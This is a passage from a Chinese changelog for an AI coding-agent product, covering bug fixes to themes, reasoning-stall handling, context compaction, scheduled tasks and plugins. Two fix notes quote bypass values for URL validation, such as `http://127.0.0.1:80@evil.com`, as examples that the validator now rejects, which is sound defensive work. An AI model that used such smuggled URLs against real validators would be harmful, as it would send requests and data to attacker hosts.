已变成 `vs`）。于是启动首帧是浅色；打开设置再切回文件时 Monaco 组件重新挂载，此时主题
已在 knownThemes 中，`setTheme` 才生效——与用户观察完全一致。

**证据**：新增 e2e 用例「启动即用自定义主题打开文件不会回退为浅色」预置
`base=github-dark` 后打开文件。负向验证（临时移除启动注册）读取编辑器背景为
`rgb(255, 255, 254)`（`vs` 浅色）；修复后为 `rgb(13, 17, 23)`（GitHub Dark `#0d1117`）。

**修复**：

- `editorThemes.ts` 新增 `loadPersistedCustomTheme()` 与 `bootstrapEditorThemes()`；
  `main.tsx` 在 `ReactDOM.createRoot` 之前注册全部内置主题 + 持久化的自定义主题，
  保证任何 Monaco 实例的首次 `setTheme` 都能命中已注册主题名。
- 自定义主题配置的 localStorage 键与读取逻辑收敛到 `editorThemes.ts`，
  `useEditorTheme` 复用同一份归一化逻辑，避免启动引导与运行时读取分叉。

**设置页体验**：自定义主题的修改本来就是「即时写入 localStorage + 广播给编辑器」，
没有独立的后端保存动作，因此不需要新增「保存并应用」按钮；缺的是可见反馈——设置页是
工具 Tab，打开时主编辑器已被替换卸载，改色后看不到任何变化。

- 新增 `EditorThemePreview`：在自定义主题区域嵌入只读 Mini Monaco，颜色改动即时重定义
  `sinocode-custom` 并重绘；示例代码用 Rust（Monarch 主线程分词），不额外拉起 ts.worker。
- 新增 i18n 键 `settings.appearance.custom_theme_preview`（中英同步）。

**验证**：`cd gui && npm run typecheck`、`npm run test`（717 passed / 1 skipped）、
`npm run test:e2e`（12 passed，含新增启动主题回归与既有自定义主题用例）、
`pwsh ./scripts/check-wiring.ps1`（156 条契约全通过）、
`pwsh ./scripts/check-file-sizes.ps1`（785 文件无新增超限）。

## [1.0.627] — 2026-12-04

### 修复：纯思考停摆改为「进展感知 + 4..12 静默递进提醒」，第 13 轮才终止

**根因**：2026-12-04 14:48 会话（`session_202612041444241860000.jsonl`）两轮尝试都连续
7 轮只产出 reasoning、没有正文和工具调用（rec34–56、rec70–90），旧实现固定 6 轮预算，
第 7 轮直接 `ErrorOccurred`。这些推理是「拆 4 组派发子代理审计」的同义改写，与更早轮次的
8-gram 覆盖率最高仅 0.47，纯文本重复检测无法命中；模型本身有正常响应，不属于「模型
不可用」，因此自动切换模型的 `try_model_recovery` 路径本来就不该被触发。

**改造**（`agent/heuristics.rs`、`agent/step_decide.rs`）：

- 提醒节奏：1–3 轮完全静默，4–6 轻提醒、7–9 升级、10–12 强提醒，全部以 system 消息注入，
  不发送用户可见 Warning；第 13 轮才红字终止。
- 进展感知：本轮推理与更早轮次不重复、且不以「马上调用工具」行动计划收尾时，计数重置为
  新周期第 1 轮；工具调用/可见正文/成功切换模型都会清零。新增
  `reasoning_has_pending_action_tail` 回看最后 3 句，专门识别「改写措辞重复同一计划」
  （真实事故每轮都以 `Let me dispatch` / `I'll dispatch` 等收尾）。
  `last_inference_had_thinking` 为真但思考未落进消息历史时不允许重置，避免 13 轮上限
  永远够不到。
- 边界：切模型仍只由推理报错（认证/429/连通性/模型不可用）与守卫兜底触发；第 13 轮红字
  明确说明「模型有正常响应、不会自动切换模型」。

**配套**（`agent/run_loop.rs`、`agent/construct.rs`、`agent/memory_accessors.rs`）：

- 纯思考轮不再计入 8 次无正文迭代 / 180s 无正文 / 600s 墙钟守卫（这些守卫会在第 4 轮
  左右抢先切模型），改由 13 轮阶梯 + `agent_timeout_secs` 约束；工具调用轮即使带
  reasoning 也不会被误豁免（新增 `is_thinking_only_round` 单测）。
- 强制工具选择只在连续重复 ≥4 轮且 provider 支持时启用，长推理本身不再触发。

**调整**（`agent/heuristics.rs`、`agent/mod.rs`、GUI 设置）：

- `thinking_only_timeout_secs` 默认 180 → 600（配置允许的上限），单轮长推理不再被
  3 分钟误中断；跨轮空转仍由 4..12 提醒与第 13 轮上限收敛。
- `agent_timeout_secs` 默认 1800 → 3600（产出感知滚动超时），给多轮代码审查留出余量；
  GUI 设置回退值/说明、前端 `isRunning` 兜底（3700s）与示例配置同步更新。

**验证**：`cargo fmt --all -- --check`、`cargo clippy -p sinocode-core --all-targets -- -D warnings`、
`cargo test -p sinocode-core --lib`（2668 passed）、`pwsh scripts/check-wiring.ps1`
（152 项契约，0 失败）。真实会话 13 条改写行动计划已固化为回归测试
`think_only_paraphrased_action_intent_still_reaches_hard_stop`（随本主题迁入
`agent/tests/part3.rs`，即「无进展空转熔断」测试文件；part2 从 8160 回落到 7895 行，
满足 8000 行体积棘轮——按主题迁移而非无语义切割）。

## [1.0.626] — 2026-12-04

### 修复：全仓 bug 审计确认的 24 处缺陷

本轮对 `sinocode-plugins`、CLI（入口/RPC/命令层/slash/REPL/TUI）、GUI 前端做逐行复核，
只修经代码证据确认的问题；存疑项与设计取舍未动。完整证据与复核边界见
`docs/bug-audit-2026-12-04.md`。

**插件与配置导入**

- 默认市场源被迁移逻辑无条件补回，用户 `remove` 掉的默认源每次启动都会复活：
  迁移改为仅在配置仍含旧版遗留标记时执行（`marketplace.rs::needs_legacy_migration`）。
- Windows 跨盘符路径被误判为同源（`C:\proj` 与 `D:\proj`、`/a/proj` 与 `/b/proj`）：
  比较键保留 `Prefix` / `RootDir`（`resolution.rs::strip_lexical`）。
- 导入 `settings.json` 时目标为合法非对象 JSON 会 panic、损坏文件被静默覆盖：
  改为明确报错且不动原文件。
- 导入 MCP 配置整体重写 `mcp/servers.json`，丢失 `x-sinocode-on-demand` 等顶层键：
  改为只更新 `mcpServers` 键；目标文件用 snake_case `mcp_servers` 时沿用原键名，
  避免 `McpServersFile` 的 serde alias 同时命中两个键报 `duplicate field`。
- settings.json 的 hook `if` / `timeout` / `async` 被解析丢弃；显式 `mode: observer`
  未参与派发与结果改写过滤（Observer 语义失效）；hook 命令的 stdin 写入在超时保护
  之外，命令不读 stdin 时可永久阻塞：三处分别补齐解析、统一改用 `is_observer()` /
  `effective_timeout_secs()`、让 stdin 写入与等待子进程共享同一 deadline。
- WASM 扩展重复注册仍报告 `Loaded`：检查 `register_extension` 返回值，重复时
  warn 并标记 `Failed`。

**CLI 入口 / RPC**

- RPC turn 跨整个执行期持 state 锁，`get_state` 阻塞 stdin 读循环导致 `abort` 失效：
  turn 任务改用局部 `TurnState`，只在开始/结束短暂取锁。
- 崩溃恢复快照 id 未回写 `session.session_id`，`--resume` 快照 id 必然对不上：
  生成后立即回写。
- `--output` 写文件失败仍 exit 0：改为向上返回错误。
- JSONL 事件 `println!` 在下游管道提前关闭时 panic（退出码 101）：
  改用 `writeln!` 并忽略 `io::Result`。

**CLI 命令层**

- `config set` 写入越界数值/非法枚举，会导致下次加载整段 agent 配置被静默重置：
  新增 `parse_agent_bounded` / `validate_permission_mode`，范围与
  `AgentLoopConfig::validate()` 对齐。
- `session import` 同名 ID 直接覆盖已有会话：改为报错并提示 `--id`。
- `session export` 未知格式静默回落 JSON：改为报错并列出支持的格式。
- `provider` 的 `Active` scope 绕过工作区信任门：补上 `is_workspace_trusted` 校验。
- provider 提示指向不存在的 `set-key-env` 子命令：改为提示在 `config.toml` 设置
  `api_key_env`。

**REPL / slash**

- `/init` / `/init!` 写进程 cwd 而非会话项目根：改用 `session.project_dir`
  （启动确认可改写项目根，但不切换进程 cwd）。
- `/resume` 选择器把项目分组标题计入会话索引：编号/高亮/滚动整体错位；
  改为会话索引与绘制行数分离，并按同一分组展平顺序构建列表，
  确保回车载入的正是高亮那条。

**GUI**

- 切换会话时输入草稿串台（保存 effect 先于恢复 effect 执行）。
- ChatPanel `reload-active-session` 与 Layout `config-reloaded` 监听在
  `listen()` await 返回前卸载时无法注销，逐次泄漏。
- 设置页是编辑器工具标签，切到文件预览后重挂会跳回「模型设置」：
  记住并恢复上次停留的主标签与模型子标签（存储不可用/脏值静默降级）。

**TUI**

- `!` / `!!` 命令被拒绝（推理中 / Plan 模式）时输入与草稿已被清空：改为先确认
  启动成功再清输入。
- 两条本地命令并发时结果按「末条」串位：新增 `local_command_inflight` 闸门。

验证：`cargo test -p sinocode-plugins --lib`（288 passed）、
`cargo test -p sinocode-cli`（654 passed; 1 ignored）、
`cargo clippy -p sinocode-cli -p sinocode-plugins --all-targets -- -D warnings`、
`cargo fmt -p sinocode-cli -p sinocode-plugins -- --check`、
`cd gui && npm run typecheck && npm run test`（713 passed; 1 skipped）。

## [1.0.625] — 2026-12-03

### 变更：生图/视频模型并入「模型设置」，官方插件目录移除三个连接器

**设置页合并**：左侧菜单的「生图模型」「视频模型」不再各占一项，统一收进「模型设置」，
用页内顶部 TAB（文本模型 / 生图模型 / 视频模型）切换。

- `TabId` 移除 `image_model` / `video_model`，新增 `ModelSubTabId` 与 `MODEL_SUB_TABS`；
  `renderTabContent` 在 `activeTab === "model"` 且子标签非 `text` 时直接渲染
  `MediaModelSettings`，`text` 分支在原模型页顶部插入同一 TAB 栏。
- 旧深链（`sinocode:settings-tab` 事件 / `SETTINGS_TAB_STORAGE_KEY`）里的
  `image_model` / `video_model` 由 `jump()` 重定向到 `model` + 对应子标签，后端
  `open_settings(app, tab)` 与历史 sessionStorage 不需要同步改常量。
- 新增 i18n 键 `settings.model_tab.text` / `settings.model_tab.aria`（中英同步）；
  `settings.tab.image_model` / `settings.tab.video_model` 保留给子标签复用。

**官方插件目录清空**：OpenViking 上下文数据库、Playwright 浏览器自动化、Tavily 联网搜索
三个内置条目与用户自行配置的 MCP 服务器能力完全重复，官方目录不再分发它们。

- `CATALOG_ENTRIES` 缩为空数组，删除三个条目的生成函数与 `SKILL_MD` 常量；
  通用引擎（`install_builtin` / `preserve_secrets` / `normalize_mcp_base` /
  `CatalogParamField` 密钥保留）保持不变，新增条目仍只需追加一个 `CatalogEntry`。
- 测试改为用 `#[cfg(test)]` 专用 `TEST_ENTRY` 覆盖引擎：参数必填校验、render 生成
  `x-sinocode-on-demand` 服务、重装保留密钥、GBK `servers.json` 读回；另加
  `catalog_has_no_official_entries` 断言三个旧 id 不再出现。
- 设置页插件区空态文案改为说明这些连接器已移除、请在「MCP 服务器」自行配置；
  `plugin_catalog_test_connection` 的服务器名改为 `catalog-connection-test`。

验证：`cargo check -p sinocode-plugins`、`cargo test -p sinocode-plugins --lib`（282 passed）、
`cargo check -p sinocode-gui --all-targets`、`cargo clippy -p sinocode-plugins -p sinocode-gui
--all-targets -- -D warnings`、`cd gui && npm run typecheck && npm run test`（687 passed）、
`pwsh ./scripts/check-wiring.ps1`、`pwsh ./scripts/check-file-sizes.ps1`。

### 修复：自定义编辑器主题的未覆盖元素显示为黑色

**根因**：`Settings.tsx` 的自定义颜色取色器把未覆盖项硬编码回退成黑色
（`value={overridden?.slice(0, 7) ?? "#000000"}`），因此一选「自定义」主题，
18 个元素全部显示 `#000000`。实际上 `buildCustomTheme` 早就从基底主题继承了颜色
（渲染结果是对的），错的是设置页给用户看的初值——用户以为必须逐项从黑色重新配色。

- `editorThemes.ts` 新增 `resolveCustomThemeBaseColors(base)`，按基底主题列出全部
  可编辑项的生效颜色；派生项 `minimap.background` 复用 `editor.background`（原先
  `buildCustomTheme` 里写死 `#00000000` 透明黑，现统一走同一兜底 `baseColorOf`）。
- `Settings.tsx` 用 `useMemo` 缓存基底颜色映射，取色器取 `overridden ?? baseColor`：
  未覆盖项显示 One Dark 的 `#282c34` / `#abb2bf` 等真实颜色，悬停提示标注「继承」；
  切换基底（如改到 Quiet Light）后未覆盖项随之变化，已覆盖项保持不变。
- 从某款内置主题切到「自定义」时，基底自动沿用那款主题（`isCustomThemeBaseId(editorTheme)`
  守卫，`follow` / `custom` 不动），「在 One Dark 上小修」无需再手动选一遍基底；该动作
  **仅在还没有任何覆盖项时**执行，避免切回内置主题再切回来时把用户调好的配色重置。
- 新增 `preserveBaseAlpha(color, baseColor)`：`<input type="color">` 只输出 6 位，而
  选中区 / 滚动条等在基底里带透明度（如 `scrollbarSlider.background` = `#4b526380`），
  写回覆盖项时保留基底 alpha，否则用户改一次颜色就会把半透明元素变成不透明。
- 回归：`editorThemes.test.ts` 新增基底颜色非黑 / 映射与 `buildCustomTheme` 逐项一致 /
  全部为合法十六进制 / 基底守卫 / alpha 保留 4 组断言；`Settings.customTheme.test.ts` 静态
  断言生产代码里不再出现 `"#000000"` 回退与裸写 `e.target.value`；e2e `smoke.spec.ts` 新增
  「自定义主题取色器继承基底颜色」与「已有自定义配色时不因切换主题被重置」两例：前者验证
  One Dark `#282c34` / GitHub Light `#ffffff`，后者验证基底与覆盖项在主题往返后保持，且
  改滚动条颜色后 localStorage 里仍是 `#abcdef80`（alpha 未丢）。

验证：`cd gui && npm run typecheck && npm run test`（704 passed, 1 skipped）、
`npx playwright test`（10 passed）、`pwsh ./scripts/check-wiring.ps1`（152 条契约全通过）、
`pwsh ./scripts/check-file-sizes.ps1`（781 个文件无新增超限）。

## [1.0.624] — 2026-12-03

### 修复：渠道回合不再劫持 GUI 当前会话（会话串档）

复核近 10 次提交时确认：`process_channel_message` 只把 `current_session_id` 指向
渠道会话，却没有载入该会话的历史。后果是

1. GUI 当前会话的历史被 `send_message_impl` 增量落盘进渠道会话文件；
2. 渠道模型看到的是 GUI 的对话上下文，而不是渠道会话自己的；
3. 回合结束后指针仍停在渠道会话上，用户在 GUI 发的下一条消息被写进渠道会话。

另外渠道回合的 `agent-event` 全部 emit 到前端（前端不按 `session_id` 过滤），渠道
对话会实时串进用户正打开的会话标签。

- 新增 `AppState::channel_session_view()`：渠道回合在**独立会话视图**上运行，
  `current_messages` / `current_session_id` / `current_events` / 上下文快照 / 迭代
  计数 / 工具决策全部换成独立 Arc；与宿主仍共享 `agent_handle` / `send_lock` /
  审批与 ask_user 通道 / E4 队列，保持渠道回合与 GUI 回合串行、可被用户取消。
- `hydrate_channel_session_view` 先把渠道会话已落盘的历史载入视图，避免以空历史
  起跑把渠道会话原有对话覆盖成单条消息（渠道多轮连续性由此保留）。
- 视图态下不向前端 emit agent-event、不改任务栏窗口名、不用未知 sessionId 驱动前端
  标签改名（`channel_view` 标志）；渠道侧"正在处理中/完成"回发不受影响。
- 新增接线契约 `channel-session-isolation`（needle `state.channel_session_view()`），
  防止回退成直接复用窗口级会话字段。

### 修复：媒体 base_url 的 userinfo 绕过

`validate_media_base_url` 取 authority 后按 `:` 切 host：`http://127.0.0.1:80@evil.com`
切出的 "host" 是 `127.0.0.1`，但 URL 语义里的真实主机是 `@` 之后的 `evil.com`，明文
请求会发往外部域名。现在 authority 含 `@` 直接拒绝，端口必须是纯数字
（`127.0.0.1:abc`、`127.0.0.1:` 同样拒绝）；补 5 条回归断言。

### 修复：渠道队列「取全部再放回」导致乱序

`process_channel_message` 旧实现先 `take_channel_input()` 取走整个队列，再把除
首条以外的消息 `extend` 放回；取与放之间若新消息入队，`extend` 会让它排到旧消息
**前面**，破坏 FIFO。改为 `pop_channel_input()` 在锁内原子弹出队首，其余消息原位
不动，并补 `pop_channel_input_is_fifo_and_leaves_others_in_place` 回归。

### 修复：`context-edit-projection` 接线契约覆盖不足

`request_messages(` 实际有 4 个生产文件（`memory_accessors.rs` 定义 + `step_infer.rs`
两路 + `tool_execution.rs` 续写 + `run_single.rs` 子代理单轮），契约 `minFiles` 只有 3，
删掉任一路仍会通过。提升到 4 并在 note 补注 `run_single.rs`。

### 修复：压缩摘要跨轮/跨引擎丢失 + 策略阈值不生效

三处口径问题叠加，导致「压缩后模型忘任务目标、重复问已交代需求」和「小窗口模型
策略表只是摆设」：

- **摘要只在字段里、没回到 builder**：GUI/TUI 每轮新建引擎、REPL `/model` 轮间重建，
  压缩摘要只以一条 `[已压缩历史摘要]` system 消息留在历史里；而 `step_build_prompt`
  每轮 drain 开头 system，不重建 builder 就等于下一轮 prompt 丢掉压缩语义。
  新增 `AgentLoop::rehydrate_compaction_state_from_history()`：从历史信封反向提炼
  `compacted_summary`、把信封移出 `messages`（避免展示层多一条 system + 重复注入）、
  再 `reinject_summary_envelope()` 写回 builder（幂等，原地替换并修正 `budget.used`）。
  `set_messages` 末尾自动调用。
- **无条件清空误伤同会话续轮**：`run_loop`/`run_single` 任务入口原本无条件
  `clear_compaction_state()`，把快照恢复带入的**同一会话**摘要也清掉，压缩只生效一轮。
  改为按装配期置位的 `compaction_summary_carried` 区分：外部带入（快照/历史信封）→
  `reset_task_compaction_gates()` 保留摘要本体、只重置任务级闸门；否则按 R28 清空。
  REPL 复用同一引擎跑完一个任务时该标记仍为 false，跨任务隔离不受影响。
- **策略阈值从未生效**：`compaction_model_policies` 的 `threshold_ratio` 此前只在
  `step_compact` 里打 debug 日志，触发判定仍读全局值。新增
  `effective_compaction_threshold()`（全局阈值 × 策略比例，clamp 到窗口容量，基准取
  **配置**而非 builder 值以免粘滞），`step_prompt` 每轮据此判定并同步写入 builder，
  让 4 层管线的尾部预算与触发判定口径一致。
- **引擎预算窗口取 min**：`AgentLoop::new` 的预算窗口改为 `min(用户 override, provider
  真实窗口)`。此前只按 provider：用户调小窗口（收紧成本）时阈值与管线仍按大窗口算；
  只按设置则默认 200K 遇 32K 模型「永不触发压缩」直接 400。
- **信封识别改前缀匹配**：`is_compaction_summary_envelope` 由 `contains` 改
  `starts_with`（三种标记），避免「Tier1 系统提示 + 历史信封」合并块被误判成信封，
  连系统提示一起被剥走/删除。
- **CLI `/compact` 对齐 GUI 空闲态**：`/clear` 显式 `clear_compaction_state()`（否则
  `set_messages` 末尾 rehydrate 把旧摘要重新写回 builder）；`/compact` 空闲时补
  `PreCompact` Gate / `PostCompact` Observer、摘要 provider 走
  `resolve_summarization_target` 优先级链（修「拿模型名当 provider 名查表」导致跨
  provider 路由失效）、策略 `max_tokens` 上限、压缩后同步 `ContextSnapshot` 槽；
  `Ok(None)` 还原 `session.messages`（`mem::take` 已掏空）。运行中排队走
  `queue_manual_compact`。
- **TUI `/compact` 复用同一路径**：`ManualCompactDone`/`ManualCompactFinished` 事件、
  `compact_inflight` 期间挡住新回合/`/clear`/`/new`、`make_session_data` 携带
  `context_snapshot` 并贯穿 save/export/fork/exit、引擎适配器补
  `rehydrate_compaction_state_from_history()`。

验证：`cargo test -p sinocode-core --lib`（2662 通过，含 part3 六个压缩生命周期回归）、
`cargo test -p sinocode-cli --bin sinocode`（649 通过 / 1 ignored）、
`cargo fmt --all -- --check`、`cargo clippy --workspace --all-targets -- -D warnings`、
`cargo test --workspace --lib --bins`、`cargo test -p sinocode-tools --test mcp_conformance`、
`cargo metadata --locked`、`pwsh scripts/check-wiring.ps1`（152 契约 0 失败）、前端
`npm run typecheck` + `npm run test`（687 通过）+ `npm run test:e2e`（8 通过）全部通过。

### 其它复核修复

- `PluginRuntime::empty()` 也插入内置 `scheduled-tasks` Skill（此前只有 `new()` 插入，
  降级启动的空运行时拿不到该技能）。
- `ChannelConnectorManager` 并发测试的 `matches!` 改 `is_err()`，消除 clippy
  `redundant_pattern_matching`（`-D warnings` 下会挡 CI）。

验证：`cargo clippy -p sinocode-cli --all-targets -- -D warnings`、GUI crate
`--all-targets` clippy 通过；`cargo test -p sinocode-gui --lib`（118）、靶向
`commands::tests::media_base_url_validation_is_exact` 与 schedule 相关测试全绿；
`pwsh scripts/check-wiring.ps1`（152 条契约 0 失败）通过。workspace 全量验证按
发布流程在并发开发中的核心改动提交后执行。

### 优化：定时任务改为按需 Skill，不再常驻 5 个模型工具

此前 `schedule_create` / `schedule_edit` / `schedule_list` / `schedule_view` /
`schedule_cancel` 作为延迟工具常驻 `<deferred_tools>` 索引，虽不装载完整 schema，
仍每轮占用 Tier1 token。现在改为内置 `scheduled-tasks` Skill：元数据只占一行，
用户说「增加定时任务」「每天早上 9 点推送 AI 新闻」等触发词时，模型用
`read_file` 读 `skill://scheduled-tasks` 获取完整流程，再用**已有的** `run_command`
调用新增的 `sinocode schedule add|loop|once|list|remove|toggle` 子命令直接创建/管理；
不会臆造或调用这 5 个模型工具。GUI 任务面板与 TUI `/schedule` / `/loop`、REPL 命令仍可用。

- `ToolRegistry::register_builtin_tools` 不再注册 5 个 schedule_* 工具；执行体保留
  供兼容/测试，冻结清单同步移除。
- `PluginRuntime` 内置 `scheduled-tasks` Skill，随 GUI/TUI/REPL 的 Skills 元数据注入
  自动可用；`load_skill_content` 支持内置 content 直读。
- `skills/scheduled-tasks/SKILL.md` 提供自然语言→表达式速查、三端操作与安全边界。
- CLI 新增 `schedule` 子命令，写同一份 `~/.sinocode/scheduled_tasks.json`；模型不新增工具。

### 修复：禁止极短 interval 定时任务刷屏

用户级任务表里残留 4 个 `1s` 间隔、`/plan` 载荷的启用任务，GUI 每次启动都会持续发送
定时任务消息（截图里 `interval_2`/`interval_4` 反复出现），用户来不及停止。

- `parse_interval` 的最小生产间隔从 1 秒提升到 5 秒，`1s`~`4s` 注册时直接报错。
- `TaskScheduler::from_path`（`refresh_from_storage` 也经此路径）加载已有任务表时，
  自动禁用启用中的 `<5s` interval 任务并写 warning；旧任务不会被隐式删除，用户可在
  `/schedule list` 或 GUI 面板里手动删除。
- 新增 `test_from_path_quarantines_hyperseconds_interval_tasks` 与 `1s`/`4s` 拒绝测试。

### 修复：REPL/TUI 定时任务的跨宿主互斥与自管理

1.0.622 上线用户级定时任务后，三个宿主（REPL/TUI/GUI）共享同一份任务表，但只有 TUI/GUI
的常驻 watcher 走 `TriggerHost` 触发权，REPL 侧三处未接线——并行运行时会重复触发，且
REPL 的 `/tasks` 文案与 TUI 的 `/schedule` 能力都有缺口。本版把两侧补齐并对齐语义。

- **REPL 接入触发宿主锁**：`handle_interactive` 装配 `TriggerHost::acquire()`；
  `repl/pump.rs::fire_due_tasks` 每拍 `beat_or_retry()`，只有持有者 `tick`，其余只
  `refresh_from_storage()`。抽出的 `advance_scheduler` 直接断言「非触发宿主刷新但绝不推进」，
  防止 `tick` 被无条件调用后同一到期任务被多宿主各跑一遍（模型跑 N 遍、成本翻倍）。
- **TUI watcher 挡掉会结束会话的载荷**：此前 `/schedule "*/5 * * * *" /quit` 到点会真的
  结束 TUI。现在 `enqueue_triggered_task` 复用 REPL 的 `plan_payload`，`EndSession` 只推
  警告通知、不入队（`plan_payload` / `Payload` 提为 `pub(crate)`，判定在 REPL/TUI 只有一份）。
- **REPL `/tasks` 文案纠正 + 读盘刷新**：旧文案「这些任务只在当前 REPL 会话里触发（TUI/GUI
  不会触发它们）」与共享持久化的事实相反；改为说明「用户级共享、只有触发宿主执行一次」，
  并在列前 `refresh_scheduler` 同步别的宿主登记/推进的任务。
- **TUI `/schedule` 管理子命令**：新增 `list|ls`、`remove|rm|delete <ID>`、
  `toggle|enable|disable <ID>`，复用核心 `list_tasks`/`remove_task`/`toggle_task`，每次先
  `refresh_from_storage`。修正 `toggle_task` 返回值语义误用——它返回**切换后的启用状态**
  而非「是否找到」，停用启用中的任务会返回 `false`，原实现会误报「找不到任务」（实测
  2026-12-03）；现先判命中再切换并回显「已启用/已停用」。
- **媒体配置在 TUI/CLI 可管理**：`/config set image_model|video_model <JSON>` 进 CLI 白名单
  （与 GUI `set_config` 同形，整对象 JSON，base_url 仅 HTTPS 或精确 `http://127.0.0.1`，
  拒绝 `127.0.0.1.evil.com` 前缀绕过）；TUI `reload_config` 调 `refresh_media_tools_from_config`
  重建 `spawn_image`/`spawn_video` 执行体（注册表是活的，`build_engine` 每轮重读，下一轮模型可见）。
- **接线门禁**：新增 `schedule-trigger-host` 契约（needle `beat_or_retry`, minFiles=2：
  core 定义 + `repl/pump.rs` 调用），防止 REPL 触发权接线被静默删除。

验证：`cargo check -p sinocode-cli --bins --tests`；靶向测试 `repl::pump`（8）、
`commands::tests`（5）、`tui::tests`（191，含新增 `tui_schedule_management_reads_and_mutates_shared_table`、
`triggered_task_enqueues_executable_payloads_and_blocks_quit`、
`reload_config_refreshes_media_tools_with_new_slot_config`、
`media_config_value_keeps_json_with_spaces`）全绿；
`pwsh scripts/check-wiring.ps1`（150 条契约 0 失败 / 零引用 28，基线 29）通过。

## [1.0.623] — 2026-12-03

### 修复：纯思考空转止损、媒体能力接线与渠道队列自锁

本版汇总 2026-12-02 至 12-03 之间四组同事提交，并补上复核时确认的接线与协议边界问题。

- **纯思考空转止损**：新增过度分析/重复推理双判据（8-gram 覆盖率 + 长文本字符分布重合），
  空转轮直接注入「立即调用工具落地最小实现」提示，前 4 轮静默、第 5/6 轮才给用户黄字；
  恢复轮收敛思考预算（4096 token）和请求输出上限（24576 token），连续 2 轮停滞时对明确支持的
  provider 使用 `tool_choice: "required"`，请求投影只剥离较早的重复 `reasoning_content`、
  保留最新方案且不影响 `self.messages`。
- **协议边界修正**：`Required` 只对 OpenAI/DeepSeek 开放并可由 `compat_tool_choice=off` 关闭；
  路由分支按**实际路由 provider** 判断能力，未知能力回落 `Auto`，避免把 `"required"` 发给
  Anthropic/Gemini 等未映射协议导致 400。直连/流式回退轮次补写 `reasoning_content` 与
  `thinking_signature`，子代理过度思考后收敛 `max_tokens`，真实工具调用后恢复。
- **媒体生成接线**：补齐图片/视频模型配置的后端解析、URL 校验与热重载，注册
  `test_media_model` Tauri 命令与 DTO，e2e mock 返回真实形状；媒体工具改为 `Confirm` +
  Medium 风险并强制审批，输出路径解析拒绝绝对/根/父目录逃逸并回退到项目内生成路径。
- **渠道队列与定时任务**：ClawBot 入站消息在无活动 agent 时进入 `channel_input` 队列，
  空闲入口用 `has_channel_input()` 非破坏性判定后消费，避免 `pending_channel` 自锁；
  定时任务 REPL 测试改用纯内存调度器，不再读写用户真实任务表。
- **接线门禁**：`context-edit-projection` 契约改锚 `request_messages()`，三条请求构造路径
  统一经过 context_edit → 图片卸载 → 空转推理瘦身；`run_single` 此前绕过投影的问题一并修复。

验证：`cargo fmt --all -- --check`、`cargo check --workspace --all-targets`、
`cargo clippy --workspace --all-targets -- -D warnings`、
`cargo test --workspace -- --test-threads=1`、`cargo test -p sinocode-tools --test mcp_conformance`、
`pwsh scripts/check-wiring.ps1`（149 条契约 0 失败 / 零引用 28，基线 29）、
`cargo metadata --locked --format-version 1`、GUI `npm run typecheck` /
`npm run test`（60 文件、653 用例）/ `npm run test:e2e`（8 用例）均通过。

## [1.0.622] — 2026-12-02

### 定时任务（GUI + TUI）：用户级持久化 + 跨宿主触发锁

SinoCode 此前没有跨会话的定时执行能力，本次新增「用户级定时任务」并对标 DSH 的
host-owned tasks / ZCode 的会话侧调度，GUI 与 TUI 两个宿主均可创建并触发。

- **持久化**：任务表落 `~/.sinocode/scheduled_tasks.json`，跨 GUI/TUI/REPL 共享，
  崩溃/重启后保留。损坏文件自动备份并降级为空表（seq 回填），不会阻塞启动。
  `crates/sinocode-core/src/scheduler.rs`。
- **三种触发**：cron 表达式 / 固定间隔 / 一次性（`add_cron_task` /
  `add_interval_task` / `add_once_task`）。到点「补射一次」：触发后重排，漏掉的周期
  不堆叠；`next_wake_secs` 按 60s 分段钳制保证休眠/挂钟正确性。
- **跨宿主触发锁**（本功能最关键的难点）：GUI(Tauri 多进程)、TUI、REPL 是不同的
  进程却共享同一份任务文件。引入触发宿主锁 `~/.sinocode/scheduled_tasks.trigger`
  （复用 `usage_accounting.rs` 的 FileLock + 陈旧判定模式），同一时刻只有一个宿主
  真正 `tick`；非持有宿主只 `refresh_from_storage()` 只读刷新 + 节流重抢
  （`TRIGGER_HOST_RETRY_SECS=60`，陈旧 `TRIGGER_HOST_STALE_SECS=180`）。
  `TriggerHost::{acquire,is_owner,beat_or_retry}` 自愈：owner 重写 pid 心跳，另一 pid
  持有则降级，瞬态错误按自有处理。保证同一到期任务不会被 N 个宿主各触发一次。
- **TUI 接线**：`crates/sinocode-cli/src/tui.rs` 的 `run_tui` 装配
  `TaskScheduler::load_user()` 并 spawn `start_dynamic_hosted` 常驻 watcher，到点把
  「⏰ 定时任务…触发」推入 `follow_ups` + `CommandNotice`；忙时排队、闲时执行。
  斜杠命令 `/schedule "<cron>" <命令或提示词>` 与 `/loop <间隔> <命令或提示词>`
  （`crates/sinocode-cli/src/tui/commands.rs`）登记任务。
- **GUI 接线**：`gui/src-tauri/src/state.rs` 的 `AppState.scheduler`
  （`TaskScheduler::load_user()`）+ `commands/chat.rs` 的
  `agent.set_scheduler(...)` 注入 + `lib.rs` 的常驻 `start_dynamic_hosted` watcher
  （到点 emit `scheduled-task-triggered` + 复用 E4 `process-queued-message` 通道：
  忙时排队、闲时执行）。`commands/scheduler.rs` 提供 8 个 Tauri 命令（list / create
  cron|interval|once / update / toggle / remove / status）。前端 `SchedulePanel.tsx`
  挂载期 invoke 全部给真实形状（`gui/e2e/mock-tauri.ts`），`/schedule` 斜杠路由
  （`gui/…/commands/slash.rs Route::Schedule`）。
- **模型侧**：`agent/schedule_tools.rs` 的 `schedule_create` / `schedule_edit` /
  `schedule_list` / `schedule_view` / `schedule_cancel` 与 TUI `/schedule`、GUI 面板
  共享同一份任务表，模型可在对话里直接登记/管理定时任务。
- **防再删接线**：`scripts/check-wiring.ps1` 新增 `schedule-hosted-runner`
  （needle `start_dynamic_hosted`, minFiles=3：core 定义 + TUI watcher + GUI watcher），
  防止任一宿主的常驻 watcher 被静默删除（此前 GUI 后端接线曾被一次误删过）。

验证：`cargo check`/`clippy -D warnings` 通过；`cargo test -p sinocode-core --lib
scheduler`（33 用例）全绿；`pwsh scripts/check-wiring.ps1` 门禁通过；GUI 前端
`npm run typecheck` / `npm run test`（59 文件 / 651 用例，含 SchedulePanel）/
`npm run test:e2e`（8 用例）全绿。`sinocode-cli`（TUI）独立编译通过。

## [1.0.621] — 2026-12-02

### 文档修正：摘要 prompt 段数口径统一（6 段非 8 段）

